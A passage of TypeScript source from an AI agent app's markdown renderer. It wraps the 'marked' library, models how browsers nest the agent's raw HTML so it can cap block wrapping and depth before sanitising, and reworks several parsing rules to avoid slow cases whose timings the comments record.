    if (!this.lost) this.start(tag, e);
    else {
      if (isBlock(tag)) this.wrapCheck();
      this.stack.push(e);
    }
    this.marked.push(e);
    this.overWrapped();
  }

  /** One of marked's blocks that isn't told to the model as an element (a
   *  code block, a rule) */
  block(): void {
    this.wrapCheck();
    // and the `\n` after it (see `reopened`)
    this.reopened.clear();
    this.overWrapped();
  }

  /** past RAW_HTML_WRAPPED by marked's blocks: the message is plain */
  private overWrapped(): void {
    if (this.counts.wrapped > RAW_HTML_WRAPPED) throw new RangeError(`markdown: more than ${RAW_HTML_WRAPPED} blocks in raw inline elements`);
  }

  /** A block starts (marked's or the agent's) where the stack is now: if
   *  its parent is an inline element the agent left open, the browser lays
   *  out a block in an inline one, which grows faster than the blocks do,
   *  and it counts toward RAW_HTML_WRAPPED. Its parent is the nearest
   *  element that reaches the DOM: not one DOMPurify removes keeping its
   *  content (an unknown or JSX tag, `<button>`, `<form>`: its content is
   *  moved up), not a formatting element a block's end closed
   *  that nothing opened again yet (`reopened`), not a tag-like text (unless the
   *  tokenizer's state is lost, and then never a block). Blocks inside a
   *  block (a list's items, a quote's paragraphs) cost what they cost
   *  anywhere. */
  private wrapCheck(): void {
    for (let k = this.stack.length - 1; k >= 0; k--) {
      const e = this.stack[k];
      const kept = PURIFY_KEPT.has(e.name);
      if (e.fake) {
        if (!this.lost || !kept || isBlock(e.name)) continue;
      } else if (isBlock(e.name)) {
        return;
      } else if (e.live || !kept || this.reopened.has(e)) {
        continue;
      }
      this.counts.wrapped++;
      return;
    }
  }

  /** marked's end tag of the innermost one */
  exit(): void {
    const e = this.marked.pop();
    if (e === undefined) return;
    const name = e?.name;
    if (e) e.live = false;
    if (name === undefined || this.rawText !== null || this.lost) return;
    this.close(name);
    // marked's `\n` after a block's end opens what that end closed again,
    // around what follows (see `reopened`)
    if (isBlock(name)) this.reopened.clear();
  }

  /** whether the depth or a count is past its cap */
  private over(): boolean {
    const c = this.counts;
    return (
      (this.lost && this.strict) ||
      this.depth > RAW_HTML_DEPTH ||
      c.costly > RAW_HTML_COSTLY ||
      c.items > RAW_HTML_ITEMS ||
      c.rules > RAW_HTML_RULES ||
      c.table > RAW_HTML_TABLE ||
      c.wrapped > RAW_HTML_WRAPPED
    );
  }

  /** a start tag's share of the counts */
  private count(name: string, attrs: [string, string][]): void {
    const c = this.counts;
    if (name === "li") c.items++;
    else if (name === "hr") c.rules++;
    else if (name === "table" || TABLE_PARTS.has(name)) c.table++;
    if (!KEPT_TAGS.has(name) || attrs.some(([a]) => !FREE_ATTRS.has(a) && a !== "dir")) c.costly++;
  }

  /** Reads one raw HTML token and says how much of it may pass on: all of
   *  it, or the part before the tag (comment…) that would take the depth
   *  past RAW_HTML_DEPTH or a count past its cap. The model is left as it
   *  was before that tag, and the rest renders as text. A cut is made only
   *  where the tokenizer is between tags (or at the token's start), so the
   *  part passed on ends where text may follow. Linear in the token, times
   *  the stack's height. */
  take(html: string): number {
    const save = (at: number) => ({
      at,
      stack: [...this.stack],
      rawText: this.rawText,
      lost: this.lost,
      counts: { ...this.counts },
      reopened: new Set(this.reopened),
    });
    let mark = save(0);
    const back = (): number => {
      this.stack = mark.stack;
      this.rawText = mark.rawText;
      this.lost = mark.lost;
      this.reopened = mark.reopened;
      Object.assign(this.counts, mark.counts);
      return mark.at;
    };
    /** every `<` + letter in html[from, to) counts as an opening tag (and
     *  as a costly one where the tokenizer's state is not known) */
    const countAll = (from: number, to: number, costly = false) => {
      for (let i = html.indexOf("<", from); i >= 0 && i < to; i = html.indexOf("<", i + 1)) {
        if (!isAlpha(html.charCodeAt(i + 1))) continue;
        const name = tagName(html, i + 1);
        if (costly) this.counts.costly++;
        if (!VOID_TAGS.has(name)) this.stack.push({ name, live: false, fake: true });
      }
    };
    let i = 0;
    while (i < html.length) {
      if (this.lost) {
        countAll(i, html.length, true);
        break;
      }
      if (this.rawText !== null) {
        // its closing tag: `</name` then a space, `/` or `>`
        const re = new RegExp(`</${this.rawText}(?=[\\t\\n\\f\\r />])`, "ig");
        re.lastIndex = i;
        const m = re.exec(html);
        countAll(i, m ? m.index : html.length);
        if (this.over()) return back();
        if (!m) break;
        const name = this.rawText;
        const end = tagEnd(html, m.index + 2 + name.length);
        this.rawText = null;
        if (end < 0) {
          this.lost = true;
          i = m.index + 2;
          continue;
        }
        this.close(name);
        i = end;
        continue;
      }
      const lt = html.indexOf("<", i);
      // a character opens the reopened ones again where the stack is
      if ((lt < 0 ? html.length : lt) > i) this.reopened.clear();
      if (lt < 0) break;
      // the render's deadline, at every 16th tag (see "Time")
      tick();
      // between tags: what follows may be cut off here
      mark = save(lt);
      const c = html.charCodeAt(lt + 1);
      if (c === 0x21 && html.startsWith("<!--", lt)) {
        // a comment: `<!-->` and `<!--->` end at once, else at `-->` / `--!>`
        let end = html.startsWith(">", lt + 4) ? lt + 5 : html.startsWith("->", lt + 4) ? lt + 6 : -1;
        if (end < 0) {
          const a = html.indexOf("-->", lt + 4);
          const b = html.indexOf("--!>", lt + 4);
          end = a < 0 ? (b < 0 ? -1 : b + 4) : b < 0 || a < b ? a + 3 : b + 4;
        }
        // costly once; the tags in it are text to the browser, so they open
        // nothing (a README's commented-out badge row cut the message), and
        // an unclosed one holds the rest: marked's markup never has `-->`
        // or `--!>`, so only the agent's later raw HTML, counted as lost,
        // can end it
        this.counts.costly++;
        if (this.over()) return back();
        if (end < 0) {
          this.lost = true;
          break;
        }
        i = end;
      } else if (c === 0x21 || c === 0x3f || (c === 0x2f && !isAlpha(html.charCodeAt(lt + 2)))) {
        // `<!…>`, `<?…>`, `</` + not a letter: a bogus comment up to `>`
        // (`</>` is dropped the same way)
        // (no `>` in it, so no tag either: a `<b` in it opens nothing)
        const gt = html.indexOf(">", lt + 2);
        this.counts.costly++;
        if (this.over()) return back();
        if (gt < 0) {
          this.lost = true;
          break;
        }
        i = gt + 1;
      } else if (c === 0x2f || isAlpha(c)) {
        const closing = c === 0x2f;
        const at = lt + (closing ? 2 : 1);
        const name = tagName(html, at);
        const { end, attrs } = readTag(html, at + name.length);
        if (!closing) {
          // a direction worked out from the text: cut here (sameDirection)
          if (name === "bdi" || attrs.some(([a, v]) => a === "dir" && !sameDirection(v))) return back();
          this.count(name, attrs);
        }
        // `<b` in its attributes counts as well
        countAll(at + name.length, end < 0 ? html.length : end);
        if (end < 0) {
          // the browser reads on in marked's markup: an opening tag is
          // opened once a `>` comes
          if (!closing && !VOID_TAGS.has(name)) this.stack.push({ name, live: false, fake: true });
          this.lost = true;
          if (this.over()) return back();
          break;
        }
        if (this.over()) return back();
        // a start tag that isn't a block's (and `</br>`, a `<br>`) opens
        // the reopened ones again first (`legend` is no block there)
        if (closing ? name === "br" : !isBlock(name) || name === "legend") this.reopened.clear();
        if (closing) this.close(name);
        else this.start(name, { name, live: false, fake: false });
        if (this.over()) return back();
        i = end;
      } else {
        i = lt + 1;
      }
    }
    return this.over() ? back() : html.length;
  }

  /** The nearest real element `match` takes, searching from the current
   *  one: -1 when the search meets one that `stop` takes first. */
  private find(match: (name: string) => boolean, stop: (name: string) => boolean): number {
    for (let k = this.stack.length - 1; k >= 0; k--) {
      const e = this.stack[k];
      if (e.fake) continue;
      if (match(e.name)) return k;
      if (stop(e.name)) return -1;
    }
    return -1;
  }

  /** the browser pops stack[k] and every element after it; formatting ones
   *  are opened again later, so they stay (all go with `clear`: a cell's
   *  end clears them up to its marker) */
  private popTo(k: number, clear = false): void {
    const kept = clear ? [] : this.stack.slice(k + 1).filter((e) => FORMATTING.has(e.name));
    for (const e of kept) this.reopened.add(e);
    this.stack.length = k;
    this.stack.push(...kept);
  }

  /** "has an element in scope": stops at IN_SCOPE and at `more` */
  private inScope(name: string | ((n: string) => boolean), more: (n: string) => boolean = () => false): number {
    const match = typeof name === "string" ? (n: string) => n === name : name;
    return this.find(match, (n) => IN_SCOPE.has(n) || more(n));
  }

  /** "has an element in table scope" */
  private inTableScope(match: (n: string) => boolean): number {
    return this.find(match, (n) => IN_TABLE_SCOPE.has(n));
  }

  /** whether a table (or a template, whose content the parser reads like
   *  one) is open: else the table parts' tags are ignored in body */
  private inTable(): boolean {
    return this.find((n) => n === "table" || n === "template", () => false) >= 0;
  }

  /** "any other end tag": the nearest of its name, unless a special one is
   *  nearer */
  private anyOther(name: string): void {
    const k = this.find((n) => n === name, (n) => SPECIAL.has(n));
    if (k >= 0) this.popTo(k);
  }

  /** a real closing tag (the agent's or marked's) */
  private close(name: string): void {
    if (FORMATTING.has(name)) {
      // the adoption agency: that element ends; what was opened in it may
      // be moved, so it stays
      const k = this.inScope(name);
      if (k >= 0) this.stack.splice(k, 1);
    } else if (name === "br" || VOID_TAGS.has(name) || IGNORED_START.has(name)) {
      // `</br>` is a `<br>`; `</body>`, `</html>` only change the parser's
      // mode, `</head>` is ignored: nothing is popped
    } else if (name === "table" || TABLE_PARTS.has(name)) {
      if (!this.inTable()) {
        this.anyOther(name);
      } else if (isCell(name)) {
        const k = this.inTableScope((n) => n === name);
        if (k >= 0) this.popTo(k, true);
      } else if (name === "colgroup") {
        const top = this.stack.at(-1);
        if (top && !top.fake && top.name === "colgroup") this.stack.pop();
      } else {
        const k = this.inTableScope((n) => n === name);
        if (k >= 0) this.popTo(k);
      }
    } else if (HEADINGS.has(name)) {
      const k = this.inScope((n) => HEADINGS.has(n));
      if (k >= 0) this.popTo(k);
    } else if (name === "p") {
      this.closeP();
    } else if (name === "li") {
      const k = this.inScope("li", (n) => n === "ul" || n === "ol");
      if (k >= 0) this.popTo(k);
    } else if (name === "form") {
      // the form element alone leaves the stack
      const k = this.inScope("form");
      if (k >= 0) this.stack.splice(k, 1);
    } else if (SCOPED_END.has(name)) {
      // `</div>`, `</ul>`, `</blockquote>`…
      const k = this.inScope(name);
      if (k >= 0) this.popTo(k);
    } else {
      this.anyOther(name);
    }
  }

  /** a table part's start tag in a table: what it ends, what it adds */
  private tablePart(name: string, live: boolean): void {
    const implied = (n: string) => this.stack.push({ name: n, live: false, fake: false });
    // marked's own rows and sections aren't told to the model: in marked's
    // table its cells need none, in a table the agent left open in one of
    // its cells the parser adds them
    const t = this.inTableScope((n) => n === "table");
    const own = live && t >= 0 && this.marked.includes(this.stack[t]);
    if (isCell(name)) {
      const k = this.inTableScope(isCell);
      if (k >= 0) this.popTo(k, true);
      if (!own && this.inTableScope((n) => n === "tr") < 0) {
        if (this.inTableScope(isSection) < 0) implied("tbody");
        implied("tr");
      }
    } else if (name === "tr") {
      const k = this.inTableScope((n) => n === "tr");
      if (k >= 0) this.popTo(k);
      if (!own && this.inTableScope(isSection) < 0) implied("tbody");
    } else if (isSection(name)) {
      const k = this.inTableScope(isSection);
      if (k >= 0) this.popTo(k);
    }
  }

  /** a real opening tag (the agent's or marked's) */
  private start(name: string, e: Open): void {
    if (VOID_TAGS.has(name)) {
      if (name === "hr") {
        this.closeP();
        this.wrapCheck();
      }
      return;
    }
    if (IGNORED_START.has(name)) return;
    if (TABLE_PARTS.has(name)) {
      if (!this.inTable()) return;
      this.tablePart(name, e.live);
    } else if (name === "table") {
      // in a table's own context (not in a cell, nor in a template) a
      // `<table>` ends the open table first ("in table" and the modes for
      // its sections, rows, caption and column group); a model that kept
      // the outer one open read later `<td>` as cells there, where the
      // browser ignores them, and let their `</td>` pop what it nested
      const k = this.find((n) => TABLE_CONTEXT.has(n), () => false);
      if (k >= 0 && !isCell(this.stack[k].name) && this.stack[k].name !== "template") {
        const t = this.find((n) => n === "table", () => false);
        if (t >= 0) this.popTo(t);
      }
    } else if (name === "button") {
      const k = this.inScope("button");
      if (k >= 0) this.popTo(k);
    } else if (name === "li" || name === "dd" || name === "dt") {
      const same = name === "li" ? (n: string) => n === "li" : (n: string) => n === "dd" || n === "dt";
      const k = this.find(same, (n) => SPECIAL.has(n) && n !== "address" && n !== "div" && n !== "p");
      if (k >= 0) this.popTo(k);
    }
    if (P_CLOSERS.has(name)) this.closeP();
    if (HEADINGS.has(name)) {
      const top = this.stack.at(-1);
      if (top && !top.fake && HEADINGS.has(top.name)) this.stack.pop();
    }
    if (isBlock(name)) this.wrapCheck();
    this.stack.push(e);
    if (RAW_TEXT.has(name)) this.rawText = name;
    if (LOSES_STATE.has(name)) this.lost = true;
  }

  /** "close a p element", when one is open in button scope */
  private closeP(): void {
    const k = this.inScope("p", (n) => n === "button");
    if (k >= 0) this.popTo(k);
  }
}

/** Where the last run of exactly `size` tildes (no `~` right after it) that
 *  could close a strikethrough starts in `text`, or -1. marked's rule ends
 *  on `(?:\\.|[^\s~\\])(~|~~)(?=[^~]|$)`, the same tildes as the opener:
 *  the character before the run is not a space, `~` or `\`, or a `\` two
 *  before escapes it. A superset (backslash runs aren't paired up), so the
 *  rule never misses a close this one doesn't see. Linear. */
export function lastDelCloser(text: string, size: 1 | 2): number {
  for (let end = text.length; end > 0; ) {
    // the run of tildes ending at `end` (exclusive), from the right
    if (text.charCodeAt(end - 1) !== 0x7e) {
      end--;
      continue;
    }
    let start = end - 1;
    while (start > 0 && text.charCodeAt(start - 1) === 0x7e) start--;
    const c = end - size;
    if (c >= start && c > 0) {
      const before = text.charCodeAt(c - 1);
      const plain = c === start && !isJsSpace(before) && before !== 0x5c;
      if (plain || (c > 1 && text.charCodeAt(c - 2) === 0x5c)) return c;
    }
    end = start;
  }
  return -1;
}

/** `render` between marked's start and end tags of `tag`, told to the
 *  agent's raw HTML model (only when the text has a `<` at all) */
function contained(tag: string, render: () => string): string {
  if (!raw) return render();
  raw.enter(tag);
  try {
    return render();
  } finally {
    raw.exit();
  }
}

const marked = new Marked({
  hooks: {
    // the strict cut looks only at text marked writes (RawNesting.narrow)
    processAllTokens(tokens) {
      if (raw) {
        const written = withoutCode(tokens as WrittenTok[]);
        // a link reference definition is no block token (marked keeps it
        // in `tokens.links` only, unless it follows a paragraph), but every
        // `[text][ref]` writes its address and title: they count
        if (written !== null) raw.narrow(written + defsWritten((tokens as Partial<TokensList>).links));
      }
      return tokens;
    },
  },
  tokenizer: {
    url(src: string) {
      // false: marked's own rule (it will match); undefined: no link here
      return urlStartsHere(src) ? false : undefined;
    },
    del(src: string) {
      // marked's strikethrough rule reads on lazily from a `~` / `~~` to a
      // run it can close on, to the end of its text when there is none:
      // `~/p ` × 2,000 (8 KB) took 60 ms in WKWebView, a 17 KB paragraph of
      // `~/…` paths 45 ms. Where no run after the opener could close it
      // (lastDelCloser), the rule can't match: undefined, the text rule
      // takes the tildes, as after marked's own miss
      // the rule starts with a `~`
      if (src.charCodeAt(0) !== 0x7e) return undefined;
      const text = texts.at(-1);
      if (!text) return false;
      // `src` is the rest of the running inlineTokens call's text
      const at = text.src.length - src.length;
      if (at < 0) return false;
      const size = src.charCodeAt(1) === 0x7e ? 2 : 1;
      if (text.closers[size - 1] === -2) text.closers[size - 1] = lastDelCloser(text.src, size);
      return text.closers[size - 1] > at + size ? false : undefined;
    },
    // marked's own rules, counted (see BLOCK_DEPTH): marked calls
    // `this.blockquote` / `this.list` from inside them, which lands here too
    blockquote(src: string) {
      return nested(() => markedBlockquote.call(this, src));
    },
    list(src: string) {
      return nested(() => markedList.call(this, src));
    },
    lheading(src: string) {
      // see setextReach below
      const reach = setextReach(src, this.rules.block.lheading);
      if (!reach) return undefined;
      return reach >= src.length ? false : markedLheading.call(this, src.slice(0, reach));
    },
    table(src: string) {
      // marked's rule takes every line up to a blank one as rows, then turns
      // the table down when the header's cells and the delimiter's don't
      // match: `"\n-| a |\n-"` × 6,000 took 9.6 s in JavaScriptCore. Whether
      // it does depends on those two lines only, so they are asked first
      // (with a lexer that queues nothing); the whole rule runs only where
      // the table is taken.
      const second = src.indexOf("\n", src.indexOf("\n") + 1);
      if (second < 0) return false;
      const quiet = { rules: this.rules, lexer: { inline: () => [] } };
      if (!markedTable.call(quiet, src.slice(0, second + 1))) return undefined;
      // marked's rule pads every row to the header's width and hands each
      // cell to `lexer.inline`: counted there (see TABLE_CELLS)
      const lexer = this.lexer;
      const counted = {
        rules: this.rules,
        lexer: {
          inline: (cell: string) => {
            const cells = (tableCells.get(lexer) ?? 0) + 1;
            if (cells > TABLE_CELLS) throw new RangeError(`markdown: more than ${TABLE_CELLS} table cells`);
            tableCells.set(lexer, cells);
            return lexer.inline(cell);
          },
        },
      };
      return markedTable.call(counted, src);
    },
    emStrong(src: string, maskedSrc: string, prevChar?: string) {
      // undefined: not emphasis, the text rule takes the delimiter
      if (emphasisDepth >= EMPHASIS_DEPTH) return undefined;
      // marked's own rule, called here (not through `false`) so the inner
      // text it tokenizes runs one level deeper
      emphasisDepth++;
      // the running inlineTokens call's mask, made in one pass (marked's
      // own loops are kept from making it: see "marked's masks")
      const mask = masks.at(-1);
      try {
        return markedEmStrong.call(this, src, mask && mask.src === maskedSrc ? mask.masked : maskedSrc, prevChar);
      } finally {
        emphasisDepth--;
      }
    },
  },
  renderer: {
    // marked's parser, under the render's deadline, its elements told to
    // the raw HTML model (`contained`; marked's own renderer does the rest)
    paragraph(token) {
      tick();
      return contained("p", () => Renderer.prototype.paragraph.call(this, token));
    },
    heading(token) {
      tick();
      return contained(`h${token.depth}`, () => Renderer.prototype.heading.call(this, token));
    },
    blockquote(token) {
      tick();
      return contained("blockquote", () => Renderer.prototype.blockquote.call(this, token));
    },
    listitem(item) {
      tick();
      return contained("li", () => Renderer.prototype.listitem.call(this, item));
    },
    tablecell(token) {
      tick();
      return contained(token.header ? "th" : "td", () => Renderer.prototype.tablecell.call(this, token));
    },
    table(token) {
      return contained("table", () => Renderer.prototype.table.call(this, token));
    },
    em(token) {
      return contained("em", () => Renderer.prototype.em.call(this, token));
    },
    strong(token) {
      return contained("strong", () => Renderer.prototype.strong.call(this, token));
    },
    del(token) {
      return contained("del", () => Renderer.prototype.del.call(this, token));
    },
    list(token) {
      if (token.items.length > LIST_ITEMS) throw new RangeError(`markdown: a list of more than ${LIST_ITEMS} items`);
      return contained(token.ordered ? "ol" : "ul", () => Renderer.prototype.list.call(this, token));
    },
    hr() {
      if (++rules > RULES) throw new RangeError(`markdown: more than ${RULES} rules`);
      raw?.block();
      return false;
    },
    // the agent's raw HTML: past a cap (RawNesting.take), text from the tag
    // that would cross it on, its closing tags too (see "Size"); the part of
    // a block before that tag is still HTML
    html({ text, block }) {
      const passed = rawOff || !raw ? 0 : raw.take(text);
      if (passed === text.length) return false;
      rawOff = true;
      // a block's rest is a paragraph, which may open in an inline element
      // the agent left open (RAW_HTML_WRAPPED)
      if (block) raw?.block();
      const rest = esc(text.slice(passed));
      return text.slice(0, passed) + (block ? `<p>${rest}</p>\n` : rest);
    },
    // a task list's box: DOMPurify drops every <input>, so none is made
    checkbox() {
      return "";
    },
    image({ href, text }) {
      const local = localLinkPath(href);
      const to = local ? `${FILE_LINK}?p=${encodeURIComponent(local)}` : href;
      return grown(`<a href="${esc(to)}">${esc(text || href)}</a>`);
    },
    link({ href, tokens }) {
      const local = localLinkPath(href);
      const inner = contained("a", () => this.parser.parseInline(tokens));
      return grown(`<a href="${esc(local ? `${FILE_LINK}?p=${encodeURIComponent(local)}` : href)}">${inner}</a>`);
    },
    // fenced code: a placeholder only — buildCodeBlock makes the real block
    code({ text, lang }) {
      // each block is built with its controls (~0.5 KB of html more)
      if (pending.length >= CODE_BLOCKS) throw new RangeError(`markdown: more than ${CODE_BLOCKS} code blocks`);
      raw?.block();
      const i = pending.push({ text, lang: (lang ?? "").trim().split(/\s+/)[0] ?? "" }) - 1;
      return `${OPEN}${NONCE}:${i}${CLOSE}\n`;
    },
  },
});

// Every block rule is `^…` and is run on the rest of the message, but
// JavaScriptCore (the macOS webview) doesn't stop at the first position: a
// miss of `hr`, `html`, `blockquote`, `lheading`, `table` or `paragraph`
// scans to the end of the message, so the block pass is blocks × length
// there. `"a\n\n"` × 32,000 took 38 s, 99 KB of `[0]:x` definitions 7 s
// (Node: ms). Inline rules are run on the rest of the paragraph the same
// way (`tag` is `^…|^…`). A sticky copy of the same rule is tried at
// position 0 only (same matches; `lastIndex` is reset before each use, as
// marked reuses the object on every call), so a miss costs nothing.
class AtStart extends RegExp {
  exec(s: string): RegExpExecArray | null {
    // the render's deadline, at every 16th rule run (see "Time")
    if (deadline !== null && (++ruleRuns & 15) === 0) checkBudget();
    this.lastIndex = 0;
    return super.exec(s);
  }
}
type RuleSet = Record<string, unknown>;
type Rules = { block: RuleSet; inline: RuleSet } & RuleSet;
const stickyRules = new WeakMap<RuleSet, RuleSet>();
/** the same rules, every anchored one tried at the start only (and the
 *  inline set's masking rules replaced: see "marked's masks" below) */
function atStartRules(rules: RuleSet): RuleSet {
  let out = stickyRules.get(rules);
  if (!out) {
    out = {};
    for (const [k, v] of Object.entries(rules)) {
      const anchored = v instanceof RegExp && !v.global && !v.sticky && v.source.startsWith("^");
      out[k] = anchored ? new AtStart(v.source, `${v.flags}y`) : v;
    }
    const { anyPunctuation: punct, blockSkip: skip, reflinkSearch: reflink } = rules;
    if (punct instanceof RegExp && skip instanceof RegExp && reflink instanceof RegExp) {
      out.anyPunctuation = new PunctRule(punct.source, punct.flags);
      out.blockSkip = new LoopDone(skip.source, skip.flags);
      out.reflinkSearch = new NeverInLoop(reflink.source, reflink.flags);
      maskRules.set(out, { punct, skip, reflink });
    }
    stickyRules.set(rules, out);
  }
  return out;
}

// marked's masks. Before it tokenizes a text for inline syntax, marked's
// `inlineTokens` masks it for emStrong: each reference link (when the
// message has definitions), then each escape, then each code span, link
// and tag. It rebuilds the whole string at every one (`slice + "++" +
// slice`), so a paragraph costs masks × length, at every level of nesting
// again: 100 KB of `\!` took 0.2 s in Node, and 1.1 s once one character
// outside Latin-1 (`见`) made it a two-byte string; `<a>`, `` `a` `` and
// `[a](b)` the same. Here the same masks are made in one pass per call
// (`maskText`), the loops in marked find nothing (the three rules below)
// and emStrong is given the mask made here. Escapes are made exactly like
// marked's loop, which resumes where its match ended in the string it has
// just rebuilt: "++" is one shorter than an escaped astral character, so it
// skips one more character there.
interface MaskRules {
  punct: RegExp;
  skip: RegExp;
  reflink: RegExp;
}
const maskRules = new WeakMap<RuleSet, MaskRules>();
/** each running `inlineTokens` call's text and its mask (innermost last) */
const masks: { src: string; masked: string }[] = [];
/** each running `inlineTokens` call's text and, once asked, where the last
 *  strikethrough of 1 and of 2 tildes could close in it (-2: not asked yet;
 *  see lastDelCloser) */
const texts: { src: string; closers: [number, number] }[] = [];
/** while marked's escape loop runs: `anyPunctuation` finds nothing there,
 *  and matches as marked's again for the tokenizers that strip escapes
 *  with it (`blockSkip`'s loop, run right after, turns it back) */
let punctOff = false;
class PunctRule extends RegExp {
  exec(s: string): RegExpExecArray | null {
    if (punctOff) {
      this.lastIndex = 0;
      return null;
    }
    return super.exec(s);
  }
}
/** the definitions of the running `inlineTokens` call, kept from marked
 *  while its masking loops run (see hideLinks) */
let hidden: { tokens: { links?: Record<string, unknown> }; links: Record<string, unknown> } | null = null;
function restoreLinks() {
  if (hidden) hidden.tokens.links = hidden.links;
  hidden = null;
}
/** `blockSkip`: used by marked in its masking loop only, the last one */
class LoopDone extends RegExp {
  exec(): RegExpExecArray | null {
    punctOff = false;
    restoreLinks();
    this.lastIndex = 0;
    return null;
  }
}
/** `reflinkSearch`: used by marked in its masking loop only */
class NeverInLoop extends RegExp {
  exec(): RegExpExecArray | null {
    this.lastIndex = 0;
    return null;
  }
}
/** definition maps known to hold one (a definition is never taken out) */
const withDefinitions = new WeakSet<object>();
/** whether a message has link definitions, listing them once per message
 *  (an empty map lists nothing) */
function hasDefinitions(links: Record<string, unknown>): boolean {
  if (withDefinitions.has(links)) return true;
  if (!Object.keys(links).length) return false;
  withDefinitions.add(links);
  return true;
}
const masked = (s: string) => `[${"a".repeat(s.length - 2)}]`;
/** The text marked's `inlineTokens` masks `src` into, in linear time. */
export function maskText(src: string, links: Record<string, unknown> | undefined, rules: MaskRules): string {
  let s = src;
  // a lookup per match, never the list of every definition: this runs once
  // per inline pass (each paragraph, cell, link text, emphasis span)
  if (links && hasDefinitions(links)) {
    s = s.replace(rules.reflink, (m) => (Object.hasOwn(links, m.slice(m.lastIndexOf("[") + 1, -1)) ? masked(m) : m));
  }
  const punct = rules.punct;
  const parts: string[] = [];
  let cursor = 0;
  punct.lastIndex = 0;
  for (let m = punct.exec(s); m; m = punct.exec(s)) {
    parts.push(s.slice(cursor, m.index), "++");
    cursor = m.index + m[0].length;
    punct.lastIndex = cursor + m[0].length - 2;
  }
  punct.lastIndex = 0;
  if (parts.length) s = parts.join("") + s.slice(cursor);
  return s.replace(rules.skip, masked);
}

// marked's setext rule (`lheading`) is tried at every block start; on a miss
// it reads on to the end of the paragraph looking for a `===` / `---` line.
// A paragraph inside a list item is lexed one line at a time, so that is
// lines × paragraph: `"- a\n" + "  b\n"` × 24,000 took 2.1 s in Node and
// 159 s in JavaScriptCore, and at the top level a paragraph broken by
// `-- -` (a rule the setext scan reads through) did the same. The rule is
// `^(?!F)((?:.|\n(?!X))+?)\n {0,3}(=+|-+) *(?:\n+|$)`: it matches at p
// exactly when the first underline line after p's first line starts no
// later than where the greedy `(?:.|\n(?!X))+` from p stops (and F lets the
// first line start). That stop depends on the position only, so it is the
// same for every p before it; both it and the next underline are found once
// per stretch, in the text of the block pass that is running. marked's own
// rule then runs only where it can match, on the lines a match takes.
const LHEAD_GROUP = String.raw`((?:.|\n(?!`;
const LHEAD_TAIL = String.raw`+?)\n {0,3}(=+|-+) *(?:\n+|$)`;
const UNDERLINE = /\n {0,3}(?:=+|-+) *(?:\n|$)/g;
const regionProbes = new WeakMap<RegExp, RegExp | null>();
/** `^(?:.|\n(?!X))+` from marked's own setext rule, or null when its
 *  shape isn't the one above (then marked's rule always runs) */
function setextRegion(lheading: RegExp): RegExp | null {
  let probe = regionProbes.get(lheading);
  if (probe === undefined) {
    const src = lheading.source;
    const at = src.indexOf(LHEAD_GROUP);
    probe =
      at > 0 && at === src.lastIndexOf(LHEAD_GROUP) && src.endsWith(LHEAD_TAIL)
        ? new AtStart(`^${src.slice(at + 1, src.length - LHEAD_TAIL.length)}+`, `${lheading.flags.replace(/[gy]/g, "")}y`)
        : null;
    regionProbes.set(lheading, probe);
  }
  return probe;
}
/** one running `blockTokens` call: its text and what is known about it */
interface BlockPass {
  base: string;
  /** the greedy run from `from` stops at `end` (so does one from any p in between) */
  from: number;
  end: number;
  /** the first underline `\n` at or after `after` is at `under` (Infinity: none) */
  after: number;
  under: number;
}
const passes: BlockPass[] = [];
const lexers = new WeakSet<object>();
type LexerLike = {
  blockTokens: (src: string, ...rest: unknown[]) => unknown;
  inlineTokens: (src: string, ...rest: unknown[]) => unknown;
  tokens?: { links?: Record<string, unknown> };
  tokenizer?: { rules?: { inline?: RuleSet } };
};
function trackPasses(lexer: LexerLike) {
  if (!lexer || lexers.has(lexer)) return;
  lexers.add(lexer);
  const own = lexer.blockTokens;
  // list items and quotes run a pass of their own inside this one
  lexer.blockTokens = function (this: unknown, src: string, ...rest: unknown[]) {
    checkBudget();
    passes.push({ base: src, from: -1, end: -1, after: -1, under: -1 });
    try {
      return own.call(this, src, ...rest);
    } finally {
      passes.pop();
    }
  };
  const ownInline = lexer.inlineTokens;
  // emphasis tokenizes its inner text with a call of its own inside this one
  lexer.inlineTokens = function (this: LexerLike, src: string, ...rest: unknown[]) {
    checkBudget();
    texts.push({ src, closers: [-2, -2] });
    try {
      return withMasks.call(this, src, ...rest);
    } finally {
      texts.pop();
    }
  };
  const withMasks = function (this: LexerLike, src: string, ...rest: unknown[]) {
    const inline = this.tokenizer?.rules?.inline;
    const rules = inline && maskRules.get(inline);
    if (!rules) return ownInline.call(this, src, ...rest);
    const tokens = this.tokens;
    const links = tokens?.links;
    masks.push({ src, masked: maskText(src, links, rules) });
    punctOff = true;
    // marked lists every definition (`Object.keys`) before its reference
    // link loop, on every call: definitions × inline passes (3,000 of them
    // and 25,000 paragraphs took 3.2–3.9 s). Without them it skips that
    // loop; `blockSkip`'s loop, run after it and before any token, puts
    // them back (reference links need them)
    if (tokens && links) {
      restoreLinks();
      hidden = { tokens, links };
      tokens.links = undefined;
    }
    try {
      return ownInline.call(this, src, ...rest);
    } finally {
      restoreLinks();
      masks.pop();
      punctOff = false;
    }
  };
}
/** How much of `src` marked's setext rule needs: 0 when it can't match at
 *  its start, else the text through the first underline line and the blank
 *  lines after it (what a match takes; the rule reads nothing past it), or
 *  all of it when there is no shortcut. */
function setextReach(src: string, lheading: RegExp): number {
  const pass = passes.at(-1);
  const probe = setextRegion(lheading);
  if (!pass || !probe) return src.length;
  const p = pass.base.length - src.length;
  // `src` is the rest of that pass's text; anything else: no shortcut
  const { base } = pass;
  if (p < 0 || !src || base[p] !== src[0] || base[base.length - 1] !== src[src.length - 1]) return src.length;
  const nl = src.indexOf("\n");
  if (nl < 0) return 0;
  // the underline's `\n` comes after at least the first line
  const at = p + nl;
  if (!(pass.after >= 0 && pass.after <= at && at <= pass.under)) {
    UNDERLINE.lastIndex = at;
    const m = UNDERLINE.exec(pass.base);
    pass.after = at;
    pass.under = m ? m.index : Infinity;
  }
  if (pass.under === Infinity) return 0;
  if (!(pass.from >= 0 && pass.from <= p && p < pass.end)) {
    const m = probe.exec(src);
    pass.from = p;
    pass.end = p + (m ? m[0].length : 0);
  }
  // the tail's `\n` is one the run reached, or the one it stopped at
  if (pass.under > pass.end) return 0;
  let cut = pass.base.indexOf("\n", pass.under + 1);
  if (cut < 0) return src.length;
  while (pass.base[cut] === "\n") cut++;
  return cut - p;
}

{
  // the lexer assigns `tokenizer.rules` and `tokenizer.lexer` each time one is made
  const tokenizer = marked.defaults.tokenizer!;
  const own = tokenizer as unknown as { rules: Rules; lexer: LexerLike };
  let rules = own.rules;
  let lexer = own.lexer;
  Object.defineProperty(tokenizer, "rules", {
    configurable: true,
